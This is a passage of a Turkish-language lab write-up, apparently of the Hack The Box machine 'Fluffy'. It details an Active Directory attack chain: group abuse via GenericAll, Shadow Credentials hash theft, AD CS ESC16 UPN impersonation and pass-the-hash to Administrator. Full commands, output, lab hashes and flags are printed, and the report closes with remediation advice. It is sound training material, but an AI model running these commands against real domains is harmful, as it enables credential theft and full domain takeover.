**Kırılan kimlik bilgisi:** `p.agila : prometheusx-303`

---

### 4.5 Bulgu #3 — BloodHound: p.agila → SERVICE ACCOUNTS Grubu (GenericAll)

Yeni kimlik bilgisiyle BloodHound taramasını tekrarlıyoruz:

```bash
bloodhound-python -ns 10.129.147.102 -u 'p.agila' -p 'prometheusx-303' -d fluffy.htb -c all --zip
```
```text
INFO: BloodHound.py for BloodHound LEGACY (BloodHound 4.2 and 4.3)
INFO: Found AD domain: fluffy.htb
INFO: Getting TGT for user
WARNING: Failed to get Kerberos TGT. Falling back to NTLM authentication. Error: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::4adc:ac6d:4ba1:50db
INFO: Trying LDAP connection to dead:beef::4adc:ac6d:4ba1:50db
INFO: Found 1 domains
INFO: Found 1 domains in the forest
INFO: Found 1 computers
INFO: Connecting to LDAP server: dc01.fluffy.htb
INFO: Testing resolved hostname connectivity dead:beef::4adc:ac6d:4ba1:50db
INFO: Trying LDAP connection to dead:beef::4adc:ac6d:4ba1:50db
INFO: Found 10 users
INFO: Found 54 groups
INFO: Found 3 gpos
INFO: Found 1 ous
INFO: Found 19 containers
INFO: Found 0 trusts
INFO: Starting computer enumeration with 10 workers
INFO: Querying computer: DC01.fluffy.htb
INFO: Done in 00M 29S
INFO: Compressing output into 20261211054215_bloodhound.zip
```

BloodHound GUI'de şu zincir ortaya çıkıyor:

1. **P.AGILA → (MemberOf) → SERVICE ACCOUNT MANAGERS (grup)** — p.agila, bu grubun üyesi.
2. **SERVICE ACCOUNT MANAGERS → (GenericAll) → SERVICE ACCOUNTS (grup)** — bu grup, `SERVICE ACCOUNTS` grubu üzerinde tam yetkiye sahip.

**Anlamı:** `p.agila` olarak `SERVICE ACCOUNTS` grubuna kendimizi ekleyebiliriz. Bu grup muhtemelen ayrıcalıklı servis hesaplarını (gMSA, SQL servis hesabı vb.) barındırıyor; gruba girdiğimizde bu hesapların yetkilerini kullanabilir, hatta kimliklerine bürünebiliriz.

**Kendimizi SERVICE ACCOUNTS grubuna ekleme:**

```bash
bloodyad --host 10.129.147.102 -d fluffy.htb -u 'p.agila' -p 'prometheusx-303' add groupMember 'SERVICE ACCOUNTS' 'p.agila'
```
```text
[+] p.agila added to SERVICE ACCOUNTS
```

**Grup üyeliğinin doğrulanması (ilk deneme — nxc'de bu özellik kaldırılmış):**

```bash
nxc smb 10.129.147.102 -u 'p.agila' -p 'prometheusx-303' --groups
```
```text
SMB         10.129.147.102  445    DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:None) (Null Auth:True)
SMB         10.129.147.102  445    DC01             [+] fluffy.htb\p.agila:prometheusx-303 
SMB         10.129.147.102  445    DC01             [-] [REMOVED] Arg moved to the ldap protocol
```

**Yorum:** `nxc smb --groups` artık desteklenmiyor, bu özellik `ldap` protokolüne taşınmış. Grup ekleme işlemini tekrar doğrulamak için `bloodyAD` ile direkt grup üyelerini sorguluyoruz:

```bash
bloodyad --host 10.129.147.102 -d fluffy.htb -u 'p.agila' -p 'prometheusx-303' get object 'SERVICE ACCOUNTS' --attr member
```
```text
distinguishedName: CN=Service Accounts,CN=Users,DC=fluffy,DC=htb
member: CN=winrm service,CN=Users,DC=fluffy,DC=htb; CN=Prometheus Agila,CN=Users,DC=fluffy,DC=htb; CN=ldap service,CN=Users,DC=fluffy,DC=htb; CN=certificate authority service,CN=Users,DC=fluffy,DC=htb
```

**Etki:** Grup üyeliği doğrulandı ve grubun içinde üç kritik servis hesabı görünüyor: `winrm_svc`, `ldap_service`, `ca_svc`. `SERVICE ACCOUNT MANAGERS`'ın bu gruba `GenericAll` yetkisi, dolaylı olarak bu üç hesabın da (`msDS-KeyCredentialLink` özniteliği dahil) kontrolümüz altına girdiği anlamına geliyor — **Shadow Credentials** saldırısı için hazırız.

---

### 4.6 Bulgu #4 — Shadow Credentials: winrm_svc ve ca_svc Hesaplarının Ele Geçirilmesi

**`winrm_svc` üzerinde Shadow Credentials saldırısı:**

```bash
faketime -f '2026-12-11 12:51:37' certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -account 'winrm_svc' -dc-ip 10.129.147.102 -dc-host dc01.fluffy.htb
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'winrm_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'b3ab188e409c400688a509a7c0478157'
[*] Adding Key Credential with device ID 'b3ab188e409c400688a509a7c0478157' to the Key Credentials for 'winrm_svc'
[*] Successfully added Key Credential with device ID 'b3ab188e409c400688a509a7c0478157' to the Key Credentials for 'winrm_svc'
[*] Authenticating as 'winrm_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'winrm_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'winrm_svc.ccache'
[*] Wrote credential cache to 'winrm_svc.ccache'
[*] Trying to retrieve NT hash for 'winrm_svc'
[*] Restoring the old Key Credentials for 'winrm_svc'
[*] Successfully restored the old Key Credentials for 'winrm_svc'
[*] NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
```

**Not:** Komutun başındaki `faketime -f '2026-12-11 12:51:37'` kullanımı, bu makinede de Kerberos saat kayması (clock skew) sorununun önceden tespit edilip, her certipy komutunun başına doğru zaman damgasını enjekte ederek kalıcı sistem saati değişikliği yapmadan çalıştırıldığını gösteriyor.

**Etki:** `winrm_svc` hesabının NT hash'i elde edildi: **`33bd09dcd697600edf6b3a7af4875767`**

**`ca_svc` üzerinde aynı saldırının tekrarlanması:**

```bash
faketime -f '2026-12-11 12:51:37' certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -account 'ca_svc' -dc-ip 10.129.147.102 -dc-host dc01.fluffy.htb
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Targeting user 'ca_svc'
[*] Generating certificate
[*] Certificate generated
[*] Generating Key Credential
[*] Key Credential generated with DeviceID 'fced03f8a5cf42178ec3c1802f8bc29f'
[*] Adding Key Credential with device ID 'fced03f8a5cf42178ec3c1802f8bc29f' to the Key Credentials for 'ca_svc'
[*] Successfully added Key Credential with device ID 'fced03f8a5cf42178ec3c1802f8bc29f' to the Key Credentials for 'ca_svc'
[*] Authenticating as 'ca_svc' with the certificate
[*] Certificate identities:
[*]     No identities found in this certificate
[*] Using principal: 'ca_svc@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'ca_svc.ccache'
[*] Wrote credential cache to 'ca_svc.ccache'
[*] Trying to retrieve NT hash for 'ca_svc'
[*] Restoring the old Key Credentials for 'ca_svc'
[*] Successfully restored the old Key Credentials for 'ca_svc'
[*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8
```

**Etki:** `ca_svc` hesabının NT hash'i elde edildi: **`ca0f4f9e9eb8a092addf53bb03fc98c8`**. Bu hesap, ismiden de anlaşılacağı gibi AD CS ile ilişkili — ileride kritik rol oynayacak.

---

### 4.7 Root Flag'e Giden Yolda Ara Durak — winrm_svc ile WinRM Erişimi ve User Flag

```bash
evil-winrm -i 10.129.147.102 -u 'winrm_svc' -H '33bd09dcd697600edf6b3a7af4875767'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\winrm_svc\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\winrm_svc\Desktop> ls


    Directory: C:\Users\winrm_svc\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/11/2026   9:06 AM             34 user.txt


*Evil-WinRM* PS C:\Users\winrm_svc\Desktop> cat user.txt
ef5f7f9f968f25e06bacf034cb7c8c0b
```

**User Flag:** `ef5f7f9f968f25e06bacf034cb7c8c0b`

---

### 4.8 Bulgu #5 — ca_svc'nin Grup Üyeliği Analizi ve AD CS ESC16 Keşfi

`ca_svc@FLUFFY.HTB` kullanıcısının üye olduğu gruplar incelendiğinde üç grup dikkat çekiyor:

- **DOMAIN USERS:** Her domain kullanıcısının üyesi olduğu standart grup.
- **CERT PUBLISHERS:** Bu grup, AD CS üzerinde sertifika yayınlama yetkisine sahip; genellikle sertifika şablonlarını değiştirme veya yeni şablonlar yayınlama yetkisi verir.
- **SERVICE ACCOUNTS:** Zaten `p.agila`'yı eklediğimiz grup.

**Anlamı:** `ca_svc`'nin `Cert Publishers` üyeliği, AD CS üzerinde potansiyel bir **ESC4 (şablonlarda yazma yetkisi)** zafiyetine işaret edebilir — ama önce CA'nın kendisinde daha önce not ettiğimiz "Disabled Extensions" detayını `ca_svc` kimliğiyle tekrar kontrol ediyoruz, çünkü bu kimlik artık enrollment hakkına sahip:

```bash
faketime -f '2026-12-11 12:51:37' certipy-ad find -u 'ca_svc@fluffy.htb' -hashes ':ca0f4f9e9eb8a092addf53bb03fc98c8' -vulnerable -stdout -dc-ip 10.129.147.102
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Finding certificate templates
[*] Found 33 certificate templates
[*] Finding certificate authorities
[*] Found 1 certificate authority
[*] Found 11 enabled certificate templates
[*] Finding issuance policies
[*] Found 14 issuance policies
[*] Found 0 OIDs linked to templates
[*] Retrieving CA configuration for 'fluffy-DC01-CA' via RRP
[!] Failed to connect to remote registry. Service should be starting now. Trying again...
[*] Successfully retrieved CA configuration for 'fluffy-DC01-CA'
[*] Checking web enrollment for CA 'fluffy-DC01-CA' @ 'DC01.fluffy.htb'
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[!] Error checking web enrollment: timed out
[!] Use -debug to print a stacktrace
[*] Enumeration output:
Certificate Authorities
  0
    CA Name                             : fluffy-DC01-CA
    DNS Name                            : DC01.fluffy.htb
    Certificate Subject                 : CN=fluffy-DC01-CA, DC=fluffy, DC=htb
    Certificate Serial Number           : 3150FA7E60CE28AD4DAE41A1B61D8874
    Certificate Validity Start          : 2025-04-17 16:00:16+00:00
    Certificate Validity End            : 3024-04-17 16:12:16+00:00
    Web Enrollment
      HTTP
        Enabled                         : False
      HTTPS
        Enabled                         : False
    User Specified SAN                  : Disabled
    Request Disposition                 : Issue
    Enforce Encryption for Requests     : Enabled
    Active Policy                       : CertificateAuthority_MicrosoftDefault.Policy
    Disabled Extensions                 : 1.3.6.1.4.1.311.25.2
    Permissions
      Owner                             : FLUFFY.HTB\Administrators
      Access Rights
        ManageCa                        : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        ManageCertificates              : FLUFFY.HTB\Domain Admins
                                          FLUFFY.HTB\Enterprise Admins
                                          FLUFFY.HTB\Administrators
        Enroll                          : FLUFFY.HTB\Cert Publishers
                                          FLUFFY.HTB\Administrators
        Read                            : FLUFFY.HTB\Administrators
    [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates
```

**Bulgu açıklaması — ESC16 Nedir?**

Çıktıdaki kritik satır:

```text
[!] Vulnerabilities
  ESC16 : Security Extension is disabled.
```

Bu, CA'nın **`szOID_NTDS_CA_SECURITY_EXT`** (SID güvenlik uzantısı) bilgisini **hiçbir sertifikaya eklemediği** anlamına geliyor. Normalde bu uzantı, bir sertifikanın hangi kullanıcıya ait olduğunu kriptografik olarak bağlayan ve Domain Controller'ın kimlik doğrulama sırasında güvendiği bir mekanizma. Bu uzantı olmadığında, DC sertifikadaki **UPN (User Principal Name)** veya **SAN (Subject Alternative Name)** bilgisine güvenmek zorunda kalıyor — yani sertifikanın "kime ait olduğu" artık yalnızca metinsel bir alana (UPN) bağlı, kriptografik bir SID bağlamasına değil.

**Saldırı planı:**

1. `ca_svc`'nin mevcut UPN'ini oku (sonra geri döndürmek için).
2. `ca_svc`'nin UPN'ini `administrator` olarak değiştir. (`ca_svc`, kendi üzerinde yazma yetkisine sahip — bir service account'ın kendi UPN'ini değiştirebilmesi standart bir AD davranışıdır.)
3. `ca_svc` olarak `User` şablonundan sertifika talep et. CA, ESC16 yüzünden SID uzantısını eklemeyecek, ama sertifikanın içinde `administrator` UPN'i yazacak.
4. Sertifika ile kimlik doğrula. DC, SID uzantısı olmadığı için sertifikadaki UPN'e güvenecek ve bizi **Administrator** olarak kabul edecek.

---

### 4.9 Bulgu #6 — UPN Manipülasyonu ve Administrator Sertifikasının Alınması

**`ca_svc`'nin mevcut UPN'inin okunması:**

```bash
faketime -f '2026-12-11 12:51:37' certipy-ad account -u 'ca_svc@fluffy.htb' -hashes ':ca0f4f9e9eb8a092addf53bb03fc98c8' -user 'ca_svc' read -dc-ip 10.129.147.102
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Reading attributes for 'ca_svc':
    cn                                  : certificate authority service
    distinguishedName                   : CN=certificate authority service,CN=Users,DC=fluffy,DC=htb
    name                                : certificate authority service
    objectSid                           : S-1-5-21-497550768-2797716248-2627064577-1103
    sAMAccountName                      : ca_svc
    servicePrincipalName                : ADCS/ca.fluffy.htb
    userPrincipalName                   : administrator
    userAccountControl                  : 66048
    whenCreated                         : 2025-04-17T16:07:50+00:00
    whenChanged                         : 2026-12-11T17:58:13+00:00
```

**Dikkat:** `userPrincipalName` zaten `administrator` olarak görünüyor — bu, önceki bir denemede UPN'in zaten değiştirilmiş olduğunu gösteriyor. Süreci net göstermek için UPN'i kendimiz (tekrar) açıkça set ediyoruz:

```bash
faketime -f '2026-12-11 12:51:37' certipy-ad account -u 'ca_svc@fluffy.htb' -hashes ':ca0f4f9e9eb8a092addf53bb03fc98c8' -user 'ca_svc' update -upn 'administrator' -dc-ip 10.129.147.102
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Updating user 'ca_svc':
    userPrincipalName                   : administrator
[*] Successfully updated 'ca_svc'
```

**Saat farkının tekrar kontrol edilmesi:**

```bash
ntpdate -q 10.129.147.102
```
```text
2026-12-11 13:00:26.070318 (-0500) +25200.445080 +/- 0.073928 10.129.147.102 s1 no-leap
```

**`User` şablonundan sertifika talep edilmesi:**

```bash
certipy-ad req -u 'ca_svc@fluffy.htb' -hashes ':ca0f4f9e9eb8a092addf53bb03fc98c8' -dc-ip 10.129.147.102 -target dc01.fluffy.htb -ca 'fluffy-DC01-CA' -template 'User'
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 22
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
[*] Wrote certificate and private key to 'administrator.pfx'
```

**Alternatif bir deneme — UPN'e domain son eki eklenerek tekrar talep (netlik için):**

```bash
certipy-ad req -u ca_svc -hashes ca0f4f9e9eb8a092addf53bb03fc98c8 -dc-ip 10.129.147.102 -target dc01.fluffy.htb -ca fluffy-DC01-CA -template User
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Request ID is 24
[*] Successfully requested certificate
[*] Got certificate with UPN 'administrator@fluffy.htb'
[*] Certificate has no object SID
[*] Try using -sid to set the object SID or see the wiki for more details
[*] Saving certificate and private key to 'administrator.pfx'
File 'administrator.pfx' already exists. Overwrite? (y/n - saying no will save with a unique filename): y
[*] Wrote certificate and private key to 'administrator.pfx'
```

**Etki:** `administrator.pfx` sertifikası, UPN'i `administrator@fluffy.htb` olacak şekilde elde edildi.

**İz temizliği — `ca_svc`'nin UPN'inin orijinal haline geri döndürülmesi** (operasyonel temizlik ve box'ın orijinal state'ini bozmamak için önemli bir adım):

```bash
certipy-ad account -u winrm_svc@fluffy.htb -hashes 33bd09dcd697600edf6b3a7af4875767 -user ca_svc -upn ca_svc@fluffy.htb update
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[!] DNS resolution failed: All nameservers failed to answer the query FLUFFY.HTB. IN A: Server Do53:192.168.1.1@53 answered REFUSED
[!] Use -debug to print a stacktrace
[*] Updating user 'ca_svc':
    userPrincipalName                   : ca_svc@fluffy.htb
[*] Successfully updated 'ca_svc'
```

---

### 4.10 Root Flag — Administrator Sertifikasıyla Kimlik Doğrulama

**İlk deneme — saat kayması nedeniyle başarısız:**

```bash
certipy-ad auth -dc-ip 10.129.147.102 -pfx administrator.pfx -u administrator -domain fluffy.htb
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@fluffy.htb'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[-] Got error while trying to request TGT: Kerberos SessionError: KRB_AP_ERR_SKEW(Clock skew too great)
[-] Use -debug to print a stacktrace
[-] See the wiki for more information
```

**Saat farkının tekrar sorgulanması ve `faketime` ile düzeltilmiş komutun çalıştırılması:**

```bash
ntpdate -q 10.129.147.102
```
```text
2026-12-11 13:04:52.753336 (-0500) +25200.501024 +/- 0.092908 10.129.147.102 s1 no-leap
```

```bash
faketime -f '2026-12-11 13:04:52' certipy-ad auth -pfx administrator.pfx -u administrator -domain fluffy.htb -dc-ip 10.129.147.102
```
```text
Certipy v5.1.0 - by Oliver Lyak (ly4k)

[*] Certificate identities:
[*]     SAN UPN: 'administrator@fluffy.htb'
[*] Using principal: 'administrator@fluffy.htb'
[*] Trying to get TGT...
[*] Got TGT
[*] Saving credential cache to 'administrator.ccache'
[*] Wrote credential cache to 'administrator.ccache'
[*] Trying to retrieve NT hash for 'administrator'
[*] Got hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

**Etki:** ESC16 zafiyeti başarıyla istismar edildi — DC, sertifikadaki SID uzantısı olmadığı için yalnızca UPN'e güvendi ve bizi **Administrator** olarak kabul etti. Administrator'ın NT hash'i elde edildi: **`8da83a3fa618b6e3a00e93f676c92a6e`**

**Pass-the-hash ile Administrator erişimi:**

```bash
evil-winrm -i 10.129.147.102 -u 'Administrator' -H '8da83a3fa618b6e3a00e93f676c92a6e'
```
```text
Evil-WinRM shell v3.9

Warning: Remote path completions is disabled due to ruby limitation: undefined method `quoting_detection_proc' for module Reline

Data: For more information, check Evil-WinRM GitHub: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd ../Desktop
*Evil-WinRM* PS C:\Users\Administrator\Desktop> ls


    Directory: C:\Users\Administrator\Desktop


Mode                LastWriteTime         Length Name
----                -------------         ------ ----
-ar---       12/11/2026   9:06 AM             34 root.txt


*Evil-WinRM* PS C:\Users\Administrator\Desktop> cat root.txt
4625ce3f24c257853009a218f27de45b
```

**Root Flag:** `4625ce3f24c257853009a218f27de45b`

---

## 5. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | `IT` paylaşımında READ,WRITE yetkisi | Keşif aşamasında yama duyurusu PDF'inin ve kullanıcıların dosyalarının sızdırılması |
| 2 | CVE-2025-24071 (`.library-ms` istismarı) | Yazılabilir paylaşıma bırakılan payload ile `p.agila`'nın NetNTLMv2 hash'inin sızdırılması |
| 3 | `p.agila → SERVICE ACCOUNT MANAGERS → SERVICE ACCOUNTS` GenericAll zinciri | `winrm_svc` ve `ca_svc` servis hesaplarının Shadow Credentials ile ele geçirilmesi (User Flag) |
| 4 | AD CS `fluffy-DC01-CA` — ESC16 (Security Extension disabled) | `ca_svc`'nin UPN'i Administrator olarak değiştirilip Administrator kimliğine bürünülmesi (Root Flag) |

**Genel Sonuç:** Zincirin tamamı, **yazılabilir bir dosya paylaşımı, eski/yamasız bir istemci tarafı zafiyeti (CVE-2025-24071), aşırı geniş grup ACL'leri (GenericAll) ve AD CS'de devre dışı bırakılmış bir güvenlik uzantısının (ESC16)** birleşiminden oluşuyor; hiçbir bellek bozulması tabanlı exploit kullanılmadı.

---

## 6. Remediation / Mitigation Önerileri

1. **Yazılabilir Paylaşım Denetimi:** `IT` gibi paylaşımlarda sıradan kullanıcılara (`j.fleischman`) gereksiz **WRITE** yetkisi verilmemeli; dosya yükleme ihtiyacı varsa ayrı, izlenen ve en az ayrıcalıklı bir paylaşım kullanılmalı.
2. **CVE-2025-24071 Yaması:** Microsoft'un ilgili güvenlik güncellemesi tüm uç noktalara (özellikle IT personelinin kullandığı iş istasyonlarına) acilen uygulanmalı; `.library-ms` gibi potansiyel tehlikeli dosya uzantılarının ZIP arşivlerinden otomatik çıkarılıp önizlenmesi Group Policy ile kısıtlanmalı.
3. **Kurumsal Yama Yönetimi Süreci Gözden Geçirilmeli:** Bu box'ta görüldüğü gibi, bilinen kritik CVE'lerin listesinin dahi (yama duyurusu PDF'i üzerinden) dolaylı olarak saldırgana bilgi sızdırması, yama uygulama sürecinin ne kadar ertelendiğinin bir göstergesi; kritik CVE'ler için değişiklik penceresi (change window) süresi kısaltılmalı.
4. **ACL Zincirinin Kırılması:** `SERVICE ACCOUNT MANAGERS → SERVICE ACCOUNTS` gibi gruplar arası `GenericAll` devirleri BloodHound ile düzenli taranmalı; servis hesaplarını barındıran gruplar üzerinde yönetici olmayan hiçbir gruba/kullanıcıya `GenericAll`/`GenericWrite` verilmemeli.
5. **Shadow Credentials Savunması:** `msDS-KeyCredentialLink` özniteliğine yazma hakkı veren yetkiler kritik servis hesaplarında (gMSA, WinRM, CA servis hesapları) sıkı takip edilmeli; bu özniteliğe yapılan değişiklikler SIEM/EDR üzerinden izlenmeli.
6. **AD CS ESC16 Düzeltmesi:** CA'da devre dışı bırakılan `1.3.6.1.4.1.311.25.2` (Security Extension) uzantısı **yeniden etkinleştirilmeli**. Microsoft'un Mayıs 2025 güncellemeleri sonrası varsayılan davranış, bu uzantının devre dışı bırakılmasını zorlaştırmıştır; CA konfigürasyonu `certutil -getreg` ile düzenli denetlenmeli ve `msPKI-Enrollment-Flag` / CA seviyesi ayarları varsayılan güvenli değerlerde tutulmalı.
7. **UPN Değişikliklerinin İzlenmesi:** Servis hesaplarının `userPrincipalName` özniteliğindeki değişiklikler (özellikle `administrator` gibi hassas değerlere set edilmesi) olay günlüklerinde (Event ID 5136 - Directory Service Changes) izlenmeli ve anormal değişikliklerde uyarı üretilmeli.
8. **Kerberos Saat Senkronizasyonu:** Domain Controller ve istemcilerin NTP senkronizasyonu düzenli izlenmeli; sürekli saat kayması, operasyonel bir sorun olmanın yanında potansiyel saldırı girişimlerinin de bir göstergesi olabilir.

---

## 7. Appendix

### A. Kullanılan Araçlar
`nmap`, `nxc (NetExec)`, `smbclient`, `CVE-2025-24071 PoC` (Abdelrahman0Sayed), `hashcat`, `bloodhound-python` + BloodHound GUI, `bloodyAD`, `certipy-ad`, `evil-winrm`, `ntpdate`/`faketime`

### B. ACL / Yetki Zinciri Özeti

| Kaynak | Yetki | Hedef |
|---|---|---|
| j.fleischman | READ, WRITE | IT paylaşımı |
| (CVE-2025-24071) | NetNTLMv2 hash sızıntısı | p.agila |
| p.agila | MemberOf | SERVICE ACCOUNT MANAGERS |
| SERVICE ACCOUNT MANAGERS | GenericAll | SERVICE ACCOUNTS (grup) |
| p.agila (SERVICE ACCOUNTS üyesi) | Shadow Credentials | winrm_svc, ca_svc |
| ca_svc | MemberOf | Cert Publishers |
| fluffy-DC01-CA | ESC16 (Security Extension disabled) | Administrator (UPN impersonation) |

### C. Flags

**User Flag:** `ef5f7f9f968f25e06bacf034cb7c8c0b`
**Root Flag:** `4625ce3f24c257853009a218f27de45b`
